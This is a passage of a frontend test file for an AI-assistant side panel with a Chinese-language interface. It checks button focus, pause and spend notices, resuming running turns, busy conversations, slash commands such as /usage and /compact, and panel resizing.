  it('moves it from Send to Stop and back when the button changes under it', async () => {
    let finish: () => void = () => {}
    serve(
      backend({
        stored: [],
        chat: () => {
          const body = new ReadableStream<Uint8Array>({
            start(controller) {
              const encode = (chunk: object) =>
                new TextEncoder().encode(`data: ${JSON.stringify(chunk)}\n\n`)
              controller.enqueue(encode({ type: 'start' }))
              finish = () => {
                for (const chunk of say('好。').slice(1)) controller.enqueue(encode(chunk))
                controller.enqueue(new TextEncoder().encode('data: [DONE]\n\n'))
                controller.close()
              }
            },
          })
          return new Response(body, {
            headers: { 'Content-Type': 'text/event-stream', 'x-vercel-ai-ui-message-stream': 'v1' },
          })
        },
      }),
    )
    const user = userEvent.setup()
    renderPanel()
    await user.type(await screen.findByLabelText('問助理'), '在嗎？')

    await user.click(screen.getByRole('button', { name: '送出' }))

    await waitFor(() => expect(screen.getByRole('button', { name: '停止' })).toHaveFocus())
    finish()
    await waitFor(() => expect(screen.getByRole('button', { name: '送出' })).toHaveFocus())
  })

  it('gives it to the input after Continue, whose button goes away', async () => {
    let calls = 0
    serve(
      backend({
        stored: [],
        chat: () => stream(calls++ === 0 ? stoppedStream('r1', true) : say('接著查完了。')),
      }),
    )
    const user = userEvent.setup()
    renderPanel()
    const input = await screen.findByLabelText('問助理')
    await user.type(input, '一直查{Enter}')

    await user.click(await screen.findByRole('button', { name: '繼續' }))

    expect(await screen.findByText('接著查完了。')).toBeInTheDocument()
    expect(input).toHaveFocus()
  })
})

describe('AgentPanel while the AI service is paused', () => {
  const until = () => new Date(Date.now() + 15 * 60_000).toISOString()

  it('tells anyone until when and that it comes back by itself, without the error', async () => {
    serve(backend({ me: USER, pausedUntil: until(), pauseError: '' }))
    renderPanel()

    const pause = (await screen.findByText('暫停')).closest('div')
    expect(pause).toHaveTextContent(/助理暫停到 \d{2}:\d{2}/)
    expect(pause).toHaveTextContent('自動恢復')
    expect(screen.queryByText('錯誤原文')).toBeNull()
    // 照樣可以打字：被擋下時才說（`ai_paused`）。
    expect(await screen.findByLabelText('問助理')).toBeInTheDocument()
  })

  it('shows an administrator the error and the way to the AI settings', async () => {
    serve(backend({ pausedUntil: until(), pauseError: 'HTTP 503 from api.example' }))
    renderPanel()

    expect(await screen.findByText('HTTP 503 from api.example')).toBeInTheDocument()
    expect(screen.getByRole('link', { name: '到 AI 設定' })).toHaveAttribute('href', '/settings/ai')
  })

  it('says nothing while it is not paused', async () => {
    serve(backend({}))
    renderPanel()

    await screen.findByLabelText('問助理')
    expect(screen.queryByText('暫停')).toBeNull()
  })

  it('asks again once the pause is over and takes the note away', async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true })
    try {
      const api = backend({ pausedUntil: new Date(Date.now() + 2_000).toISOString() })
      serve(api)
      renderPanel()
      expect(await screen.findByText('暫停')).toBeInTheDocument()

      api.pausedUntil = null
      await vi.advanceTimersByTimeAsync(3_000)

      await waitFor(() => expect(screen.queryByText('暫停')).toBeNull())
    } finally {
      vi.useRealTimers()
    }
  })

  it('asks again when a turn ends, so a pause it caused shows up', async () => {
    const api = backend({ stored: [], chat: () => stream(stoppedStream('r1', false)) })
    serve(api)
    const user = userEvent.setup()
    renderPanel()

    api.pausedUntil = until()
    await user.type(await screen.findByLabelText('問助理'), '在嗎{Enter}')

    expect(await screen.findByText('暫停')).toBeInTheDocument()
  })
})

describe('AgentPanel after a reload while a turn is still running', () => {
  const asked = { id: 'u1', role: 'user', parts: [{ type: 'text', text: '為什麼沒入庫？' }] }

  it('picks the running turn back up and follows it to the end', async () => {
    const live = held([{ type: 'start', messageMetadata: { runId: 'r1' } }])
    const api = backend({ stored: [asked], running: 'r1', resume: live.response })
    serve(api)
    renderPanel()

    const log = await screen.findByRole('log')
    expect(await within(log).findByText('為什麼沒入庫？')).toBeInTheDocument()
    // 接上了：還在答，「停止」在。
    expect(await screen.findByRole('button', { name: '停止' })).toBeInTheDocument()
    expect(resumed).toEqual(['r1'])

    // 伺服器那一輪答完：存著的換成完整的那一份。
    api.stored = [
      asked,
      {
        id: 'a1',
        role: 'assistant',
        metadata: { runId: 'r1' },
        parts: [{ type: 'text', text: '停在審核等管理員。' }],
      },
    ]
    api.running = null
    live.push(toolThenSay('停在審核等管理員。').slice(1))
    live.end()

    expect(await within(log).findByText('停在審核等管理員。')).toBeInTheDocument()
    expect(await screen.findByRole('button', { name: '送出' })).toBeInTheDocument()
    await waitFor(() => expect(within(log).getAllByText('停在審核等管理員。')).toHaveLength(1))
  })

  it('reads the finished turn from the history when it ended before the stream was picked up', async () => {
    const api = backend({ stored: [asked], running: 'r1' })
    api.resume = () => {
      // 讀對話與重連之間它答完了：沒有可接的（204），答案在歷史裡。
      api.stored = [
        asked,
        { id: 'a1', role: 'assistant', parts: [{ type: 'text', text: '停在審核等管理員。' }] },
      ]
      api.running = null
      return new Response(null, { status: 204 })
    }
    serve(api)
    renderPanel()

    expect(await screen.findByText('停在審核等管理員。')).toBeInTheDocument()
    expect(resumed).toEqual(['r1'])
  })

  it('does not try to pick anything up when nothing is running', async () => {
    serve(backend({ stored: [asked] }))
    renderPanel()

    expect(await screen.findByText('為什麼沒入庫？')).toBeInTheDocument()
    expect(resumed).toEqual([])
  })

  it('follows the turn another tab is running when sending is turned down as busy', async () => {
    const live = held([{ type: 'start', messageMetadata: { runId: 'r9' } }])
    const api = backend({
      stored: [],
      chat: () => json({ detail: { reason: 'busy', detail: '' } }, 409),
      resume: live.response,
    })
    serve(api)
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByLabelText('問助理')
    // 另一個分頁剛開了一輪。
    api.stored = [{ id: 'u9', role: 'user', parts: [{ type: 'text', text: '別的分頁問的' }] }]
    api.running = 'r9'
    await user.type(input, '還在嗎{Enter}')

    const log = screen.getByRole('log')
    expect(await within(log).findByText('別的分頁問的')).toBeInTheDocument()
    expect(await screen.findByRole('button', { name: '停止' })).toBeInTheDocument()
    expect(resumed).toEqual(['r9'])
    expect(input).toHaveValue('還在嗎')
    live.end()
  })
})

describe('AgentPanel when another of my conversations is still answering', () => {
  const OLD = 'c-old'
  const oldAsked = {
    id: 'o1',
    role: 'user',
    parts: [{ type: 'text', text: '慢慢查一下下載\n第二行不算' }],
  }

  function busyElsewhere(): Backend {
    const api = backend({
      stored: [],
      others: { [OLD]: { messages: [oldAsked], running: 'r-old' } },
      list: [entry(OLD, '慢慢查一下下載', { running: true })],
    })
    api.chat = () =>
      api.others[OLD].running === null
        ? stream(say('好，這一則送出去了。'))
        : json({ detail: { reason: 'busy', detail: OLD } }, 409)
    return api
  }

  it('says which conversation is running, stops that reply, and sends this one again', async () => {
    serve(busyElsewhere())
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByLabelText('問助理')
    await user.type(input, '新的一則{Enter}')

    expect(await screen.findByText(/另一段對話還在回答：「慢慢查一下下載」/)).toBeInTheDocument()
    expect(input).toHaveValue('新的一則')
    await user.click(screen.getByRole('button', { name: '停止那一輪' }))

    expect(await screen.findByText(/那一輪停下了/)).toBeInTheDocument()
    expect(stoppedOthers).toEqual([OLD])
    expect(input).toHaveFocus()
    await user.click(screen.getByRole('button', { name: '送出' }))
    expect(await screen.findByText('好，這一則送出去了。')).toBeInTheDocument()
  })

  it('goes to the running conversation and follows it', async () => {
    serve(busyElsewhere())
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByLabelText('問助理'), '新的一則{Enter}')
    await user.click(await screen.findByRole('button', { name: '到那一段對話' }))

    const log = screen.getByRole('log')
    expect(await within(log).findByText(/慢慢查一下下載/)).toBeInTheDocument()
    expect(localStorage.getItem('berth.agent.conversation')).toBe(OLD)
    await waitFor(() => expect(resumed).toEqual(['r-old']))
  })

  it('does not name another conversation when the busy one is this one', async () => {
    serve(backend({ chat: () => json({ detail: { reason: 'busy', detail: CONVERSATION } }, 409) }))
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByLabelText('問助理'), '還在嗎{Enter}')

    expect(await screen.findByText(/上一則還在回答/)).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: '停止那一輪' })).toBeNull()
  })
})

describe('AgentPanel spend reminders', () => {
  it('tells an administrator, with a way to the usage page, and still lets them ask', async () => {
    serve(
      backend({
        spend: {
          alerts: [{ kind: 'threshold', today: '1.2', against: '1' }],
          unknown_today: 0,
          unknown_before: 0,
        },
      }),
    )
    renderPanel()

    expect(
      await screen.findByText(/今天估計花了 \$1\.20，超過提醒值 \$1\.00。AI 照常可用。/),
    ).toBeInTheDocument()
    expect(screen.getByRole('link', { name: '看用量' })).toHaveAttribute('href', '/settings/usage')
    expect(await screen.findByLabelText('問助理')).toBeEnabled()
  })

  it('says nothing when there is nothing to remind', async () => {
    serve(backend({ me: USER, spend: null }))
    renderPanel()

    await screen.findByLabelText('問助理')
    expect(screen.queryByText('提醒')).not.toBeInTheDocument()
    expect(screen.queryByText('費用未知')).not.toBeInTheDocument()
  })

  it('does not look all clear when some costs are unknown and the reminders leave them out', async () => {
    serve(backend({ spend: { alerts: [], unknown_today: 2, unknown_before: 1 } }))
    renderPanel()

    expect(await screen.findByText(/有 3 次呼叫的費用未知，提醒沒算進它們。/)).toBeInTheDocument()
    expect(screen.getByText('費用未知')).toBeInTheDocument()
    expect(screen.getByRole('link', { name: '看用量' })).toHaveAttribute('href', '/settings/usage')
  })
})

describe('AgentPanel slash commands', () => {
  const USAGE = {
    command: 'usage',
    turns: 2,
    compactions: 1,
    requests: 3,
    tool_calls: 1,
    input_tokens: 12000,
    output_tokens: 800,
    cache_read_tokens: 6000,
    web_searches: 0,
    tavily_searches: 2,
    cost_usd: 0.0123,
  }

  it('lists the commands while a slash is being typed, narrows them, and Escape only closes the list', async () => {
    serve(backend({}))
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByRole('textbox', { name: '問助理' })
    await user.type(input, '/')

    const hint = screen.getByRole('listbox', { name: '指令' })
    expect(
      within(hint)
        .getAllByRole('option')
        .map((option) => option.textContent),
    ).toEqual([
      '/new開一段新對話',
      '/compact壓縮這段對話，只留最後一輪',
      '/usage這段對話用了多少',
      '/status模型與上下文用了多少',
      '/pending還在等你決定的確認卡',
      '/skills助理會照著做的工作流程',
      '/history我的對話，點一段切過去',
    ])
    expect(input).toHaveAttribute('aria-activedescendant', 'agent-slash-hint-new')

    await user.keyboard('{ArrowDown}')
    expect(within(hint).getByRole('option', { selected: true })).toHaveTextContent('/compact')
    expect(input).toHaveAttribute('aria-activedescendant', 'agent-slash-hint-compact')

    await user.type(input, 's')
    expect(within(screen.getByRole('listbox')).getAllByRole('option')).toHaveLength(2)
    await user.keyboard('{Tab}')
    expect(input).toHaveValue('/status')

    await user.keyboard('{Escape}')
    expect(screen.queryByRole('listbox')).toBeNull()
    expect(screen.getByRole('log')).toBeInTheDocument()
    // 不是指令的字不出清單。
    await user.clear(input)
    await user.type(input, '為什麼')
    expect(screen.queryByRole('listbox')).toBeNull()
  })

  it('runs a command picked with the mouse', async () => {
    serve(backend({ command: () => json(USAGE) }))
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '/')
    await user.click(screen.getByRole('option', { name: /\/usage/ }))

    expect(await screen.findByRole('region', { name: '/usage' })).toBeInTheDocument()
    expect(commanded).toEqual(['/usage'])
  })

  it('completes a half-typed command on Enter, then runs it without asking the model', async () => {
    serve(backend({ command: () => json(USAGE) }))
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByRole('textbox', { name: '問助理' })
    await user.type(input, '/us{Enter}')
    // 打到一半的先補完，不執行。
    expect(input).toHaveValue('/usage')
    expect(commanded).toEqual([])
    await user.keyboard('{Enter}')

    const output = await screen.findByRole('region', { name: '/usage' })
    expect(commanded).toEqual(['/usage'])
    expect(sent).toHaveLength(0)
    expect(input).toHaveValue('')
    const facts = within(output)
    expect(facts.getByText('回覆').nextSibling).toHaveTextContent('2')
    expect(facts.getByText('壓縮').nextSibling).toHaveTextContent('1')
    expect(facts.getByText('Input token').nextSibling).toHaveTextContent('12,000')
    expect(facts.getByText('快取命中').nextSibling).toHaveTextContent('50%')
    expect(facts.getByText('Tavily 搜尋').nextSibling).toHaveTextContent('2')
    expect(facts.getByText('估計費用').nextSibling).toHaveTextContent('$0.0123')
  })

  it('says unknown when a cost or cache count is unknown', async () => {
    serve(backend({ command: () => json({ ...USAGE, cost_usd: null, cache_read_tokens: null }) }))
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '/usage{Enter}')

    const output = within(await screen.findByRole('region', { name: '/usage' }))
    expect(output.getByText('估計費用').nextSibling).toHaveTextContent('未知')
    expect(output.getByText('快取命中').nextSibling).toHaveTextContent('未知')
  })

  it('shows the model and how full the context is', async () => {
    serve(
      backend({
        command: () =>
          json({
            command: 'status',
            provider: 'anthropic',
            model: 'claude-sonnet-5-5',
            messages: 6,
            context_tokens: 32000,
            context_window: 128000,
            compact_at: 0.6,
            paused_until: null,
            web_search: true,
            tavily: true,
          }),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '/status{Enter}')

    const output = within(await screen.findByRole('region', { name: '/status' }))
    expect(output.getByText('anthropic · claude-sonnet-5-5')).toBeInTheDocument()
    expect(output.getByText('32,000 / 128,000 token（25%）')).toBeInTheDocument()
    expect(output.getByText('一輪開頭到 60% 時')).toBeInTheDocument()
    expect(output.queryByText('暫停到')).toBeNull()
    // 搜得到什麼由伺服器照設定直接說（M5.5 票 15），不問模型。
    expect(output.getByText('網路搜尋').nextSibling).toHaveTextContent(
      '伺服器端 web_search 與 Tavily',
    )
  })

  it.each([
    [true, false, '伺服器端 web_search'],
    [false, true, 'Tavily'],
    [false, false, '沒有：下一則訊息搜不到網頁'],
  ])(
    'says what the next message can search (web_search %s, Tavily %s)',
    async (native, tavily, text) => {
      serve(
        backend({
          command: () =>
            json({
              command: 'status',
              provider: native ? 'anthropic' : 'openai',
              model: 'm',
              messages: 0,
              context_tokens: null,
              context_window: 128000,
              compact_at: 0.6,
              paused_until: null,
              web_search: native,
              tavily,
            }),
        }),
      )
      const user = userEvent.setup()
      renderPanel()

      await user.type(await screen.findByRole('textbox', { name: '問助理' }), '/status{Enter}')

      const output = within(await screen.findByRole('region', { name: '/status' }))
      expect(output.getByText('網路搜尋').nextSibling).toHaveTextContent(text)
    },
  )

  it('lists the cards waiting for me, here and elsewhere', async () => {
    const card = { rows: 1, expires_at: '2026-10-28T12:00:00Z', command: 'jobs.retry_job' }
    serve(
      backend({
        command: () =>
          json({
            command: 'pending',
            cards: [
              { ...card, id: 7, status: 'pending', here: true },
              { ...card, id: 9, status: 'detached', rows: 3, here: false },
            ],
          }),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '/pending{Enter}')

    const output = within(await screen.findByRole('region', { name: '/pending' }))
    const [here, elsewhere] = output.getAllByRole('listitem')
    expect(here).toHaveTextContent('#7 jobs.retry_job')
    expect(here).toHaveTextContent('等你決定')
    expect(here).toHaveTextContent('1 列 · 這段對話')
    expect(elsewhere).toHaveTextContent('已脫離對話')
    expect(elsewhere).toHaveTextContent('3 列 · 別的對話')
  })

  it('says so when no card is waiting', async () => {
    serve(backend({ command: () => json({ command: 'pending', cards: [] }) }))
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '/pending{Enter}')

    expect(await screen.findByText('沒有在等你決定的確認卡。')).toBeInTheDocument()
  })

  it('lists the skills with their descriptions as written', async () => {
    serve(
      backend({
        command: () =>
          json({
            command: 'skills',
            skills: [
              {
                name: 'download',
                description: 'Download a movie or the episodes a series is missing.',
              },
            ],
          }),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    await user.type(await screen.findByRole('textbox', { name: '問助理' }), '/skills{Enter}')

    const output = within(await screen.findByRole('region', { name: '/skills' }))
    expect(output.getByText('download')).toBeInTheDocument()
    expect(
      output.getByText('Download a movie or the episodes a series is missing.'),
    ).toHaveAttribute('lang', 'en')
  })

  it('starts a new conversation on /new', async () => {
    serve(
      backend({
        stored: [{ id: 'u1', role: 'user', parts: [{ type: 'text', text: '舊的一句' }] }],
        command: () => json({ command: 'new' }),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    expect(await screen.findByText('舊的一句')).toBeInTheDocument()
    await user.type(screen.getByRole('textbox', { name: '問助理' }), '/new{Enter}')

    expect(await screen.findByText(/問 Berth 裡的事/)).toBeInTheDocument()
    expect(screen.queryByText('舊的一句')).toBeNull()
    expect(localStorage.getItem('berth.agent.conversation')).not.toBe(CONVERSATION)
  })

  it('picks up the compacted history after /compact, with the summary folded up', async () => {
    const api = backend({
      stored: [
        { id: 'u1', role: 'user', parts: [{ type: 'text', text: '第一句' }] },
        { id: 'a1', role: 'assistant', parts: [{ type: 'text', text: '第一個回答' }] },
        { id: 'u2', role: 'user', parts: [{ type: 'text', text: '第二句' }] },
        { id: 'a2', role: 'assistant', parts: [{ type: 'text', text: '第二個回答' }] },
      ],
    })
    api.command = () => {
      api.stored = [
        {
          id: 'u2',
          role: 'user',
          parts: [
            { type: 'data-compaction', data: { content: '- 使用者在問 **SPY×FAMILY**' } },
            { type: 'text', text: '第二句' },
          ],
        },
        { id: 'a2', role: 'assistant', parts: [{ type: 'text', text: '第二個回答' }] },
      ]
      return json({ command: 'compact', before: 4, after: 2, error: '' })
    }
    serve(api)
    const user = userEvent.setup()
    renderPanel()

    expect(await screen.findByText('第一句')).toBeInTheDocument()
    await user.type(screen.getByRole('textbox', { name: '問助理' }), '/compact{Enter}')

    expect(await screen.findByText(/已壓縮：4 則訊息/)).toBeInTheDocument()
    const log = within(screen.getByRole('log'))
    expect(log.queryByText('第一句')).toBeNull()
    expect(log.getByText('第二句')).toBeInTheDocument()
    const summary = log.getByText('較早的對話已壓縮成這段摘要').closest('details')!
    expect(summary).not.toHaveAttribute('open')
    expect(within(summary).getByText('SPY×FAMILY')).toBeInTheDocument()
  })

  it('says when there was nothing to compact, or the summary failed', async () => {
    let answer = { command: 'compact', before: 2, after: null, error: '' }
    serve(backend({ command: () => json(answer) }))
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByRole('textbox', { name: '問助理' })
    await user.type(input, '/compact{Enter}')
    expect(await screen.findByText('只有一輪，沒什麼好壓縮。')).toBeInTheDocument()

    answer = { ...answer, error: 'ModelHTTPError: 529' }
    await user.type(input, '/compact{Enter}')
    expect(await screen.findByText('ModelHTTPError: 529')).toBeInTheDocument()
    expect(screen.getByText(/壓縮沒成功，對話照舊/)).toBeInTheDocument()
  })

  it('puts an unknown command back in the box and says what is wrong', async () => {
    serve(
      backend({
        command: () => json({ detail: { reason: 'unknown_command', detail: '/compactt' } }, 422),
      }),
    )
    const user = userEvent.setup()
    renderPanel()

    const input = await screen.findByRole('textbox', { name: '問助理' })
    await user.type(input, '/compactt{Enter}')

    expect(await screen.findByText(/沒有「\/compactt」這個指令/)).toBeInTheDocument()
    expect(input).toHaveValue('/compactt')
    expect(sent).toHaveLength(0)
  })
})

// 側面板的寬度（M5.6 票 10b）：桌機的把手、鍵盤、記住寬度，窄版不畫。
describe('resizing the side panel', () => {
  it('shows a vertical separator on the desktop, labelled in both languages', async () => {
    serve(backend({}))
    renderPanel()

    const handle = await screen.findByRole('separator', { name: '調整側面板寬度' })
    expect(handle).toHaveAttribute('aria-orientation', 'vertical')
    expect(handle).toHaveAttribute('tabindex', '0')
    expect(handle).toHaveAttribute('aria-valuenow', '26')
    expect(handle).toHaveAttribute('aria-valuetext', '26 rem，用左右方向鍵調整')

    await i18next.changeLanguage('en')
    expect(screen.getByRole('separator', { name: 'Resize the assistant panel' })).toBe(handle)
  })

  it('does not draw the handle when the panel fills the window', async () => {
    serve(backend({}))
    renderInRoute(
      <AgentProvider>
        <AgentPanel narrow />
      </AgentProvider>,
      '/library',
    )

    expect(await screen.findByRole('dialog')).toBeInTheDocument()
    expect(screen.queryByRole('separator')).toBeNull()
  })

  it('drags the panel wider and clamps at both limits', async () => {
    serve(backend({}))
    renderPanel()
    const handle = await screen.findByRole('separator', { name: '調整側面板寬度' })
    const panel = document.getElementById('agent-panel')
    expect(panel).toHaveStyle({ width: '416px' })

    // 往左拖 200px＝12.5rem：面板變寬。
    fireEvent.pointerDown(handle, { button: 0, clientX: 1000, pointerId: 1 })
    fireEvent.pointerMove(handle, { clientX: 800, pointerId: 1, buttons: 1 })
    expect(handle).toHaveAttribute('aria-valuenow', '39')
    expect(panel).toHaveStyle({ width: '616px' })

    // 拖過頭：夾在 40。
    fireEvent.pointerMove(handle, { clientX: -5000, pointerId: 1, buttons: 1 })
    expect(handle).toHaveAttribute('aria-valuenow', '40')
    fireEvent.pointerUp(handle, { clientX: -5000, pointerId: 1 })
    expect(localStorage.getItem('berth.agent.width')).toBe('40')

    // 往右拖過頭：夾在 24，放手才寫進瀏覽器。
    fireEvent.pointerDown(handle, { button: 0, clientX: 0, pointerId: 2 })
    fireEvent.pointerMove(handle, { clientX: 5000, pointerId: 2, buttons: 1 })
    expect(handle).toHaveAttribute('aria-valuenow', '24')
    fireEvent.pointerUp(handle, { clientX: 5000, pointerId: 2 })
    expect(localStorage.getItem('berth.agent.width')).toBe('24')
  })

  it('stops dragging when the pointerup went missing, so a later hover does not resize', async () => {
    serve(backend({}))
    renderPanel()
    const handle = await screen.findByRole('separator', { name: '調整側面板寬度' })

    fireEvent.pointerDown(handle, { button: 0, clientX: 1000, pointerId: 1 })
    fireEvent.pointerMove(handle, { clientX: 900, pointerId: 1, buttons: 1 })
    expect(handle).toHaveAttribute('aria-valuenow', '32')

    // 沒有 pointerup（在視窗外放手）：下一次 hover 的移動不能接著拖。
    fireEvent.pointerMove(handle, { clientX: 200, pointerId: 1, buttons: 0 })
    expect(handle).toHaveAttribute('aria-valuenow', '32')
    // 收掉的那次拖動已經寫下來了。
    expect(localStorage.getItem('berth.agent.width')).toBe('32.3')
  })

  it('resizes with the arrow keys, Shift for a bigger step, and stops at the limits', async () => {
    serve(backend({}))
    const user = userEvent.setup()
    renderPanel()
    const handle = await screen.findByRole('separator', { name: '調整側面板寬度' })

    handle.focus()
    await user.keyboard('{ArrowLeft}')
    expect(handle).toHaveAttribute('aria-valuenow', '27')
    await user.keyboard('{Shift>}{ArrowLeft}{/Shift}')
    expect(handle).toHaveAttribute('aria-valuenow', '31')
    await user.keyboard('{ArrowRight}')
    expect(handle).toHaveAttribute('aria-valuenow', '30')

    for (let press = 0; press < 5; press++) {
      await user.keyboard('{Shift>}{ArrowLeft}{/Shift}')
    }
    expect(handle).toHaveAttribute('aria-valuenow', '40')
    for (let press = 0; press < 30; press++) await user.keyboard('{ArrowRight}')
    expect(handle).toHaveAttribute('aria-valuenow', '24')
  })

  it('shows the width while the handle is focused, and double-click resets it', async () => {
    serve(backend({}))
    const user = userEvent.setup()
    renderPanel()
    const handle = await screen.findByRole('separator', { name: '調整側面板寬度' })

    handle.focus()
    expect(await screen.findByText('26 rem')).toBeInTheDocument()
    for (let press = 0; press < 4; press++) await user.keyboard('{ArrowLeft}')
    expect(screen.getByText('30 rem')).toBeInTheDocument()

    fireEvent.doubleClick(handle)
    expect(handle).toHaveAttribute('aria-valuenow', '26')
    expect(localStorage.getItem('berth.agent.width')).toBe('26')

    handle.blur()
    await waitFor(() => expect(screen.queryByText('26 rem')).toBeNull())
  })

  it('remembers the width after a reload', async () => {
    serve(backend({}))
    const user = userEvent.setup()
    const first = renderPanel()
    const handle = await screen.findByRole('separator', { name: '調整側面板寬度' })
    handle.focus()
    await user.keyboard('{ArrowLeft}')
    expect(localStorage.getItem('berth.agent.width')).toBe('27')

    first.unmount()
    renderPanel()
    expect(await screen.findByRole('separator', { name: '調整側面板寬度' })).toHaveAttribute(
      'aria-valuenow',
      '27',
    )
  })
})
